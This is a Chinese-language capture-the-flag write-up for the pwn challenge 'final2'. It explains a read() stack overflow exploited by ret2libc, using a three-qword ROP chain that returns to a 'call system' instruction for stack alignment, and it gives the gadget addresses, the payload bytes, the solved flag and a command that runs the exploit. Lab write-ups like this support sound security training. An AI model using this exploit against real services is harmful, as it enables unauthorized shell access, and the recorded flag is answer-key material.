# final2（pwn，1 分）

## 结论
`CTF2{01c3b191-5513-496d-9f59-2f89242d611e}`

得分点：`read` 栈溢出 + ret2libc，**ROP 空间仅 3 qword 时 ret 到 `call system` 指令做栈对齐**。

## 环境与材料
- 目标：CTF2 靶机（SSL）
- 附件：final2.zip → `pwn`（x86-64，PIE 关 / NX 开 / partial RELRO / 无 canary）
- challenge_id：`f15d49fa-598e-44f8-b893-31d109b9153b`

## 解题过程
### 1. 信息收集
`main`：`scanf("%s", &command)`（全局 0x601079）→ `read(0, buf, 0x30)`（16 字节缓冲，溢出 32 字节）→ `valuable()`（`system("/bin/date")`）。偏移到 RIP = 24。

### 2. 关键手法（对齐）
ROP 空间只有 3 qword（`pop rdi`+`arg`+`system`），直接 ret 到 `system@plt` 时 `rsp%16==0` 会 `movaps` 崩，且无第 4 个 qword 塞对齐 ret。解法：ret 到 `valuable()` 体内的 `call system` 指令（0x4006f4），让真 `call` 压返回地址，进入 system 时 `rsp%16==8`（ABI 对齐）。

### 3. 利用
- `pop rdi;ret` = 0x400823（`__libc_csu_init` 尾部 `pop r15` 的 +1 字节）
- payload = `A*16 + B*8 + p64(0x400823) + p64(0x601079) + p64(0x4006f4)`（48 字节）
- 先 `scanf` 写入 `/bin/sh` 到 `command`，再溢出 ret

### 4. 取 flag
```
CTF2{01c3b191-5513-496d-9f59-2f89242d611e}
```
（远程 busybox 无 `/bin/date`，`valuable()` 会报错但不影响）

## 复现
```bash
python solves/final2/exp/remote_host.py
```
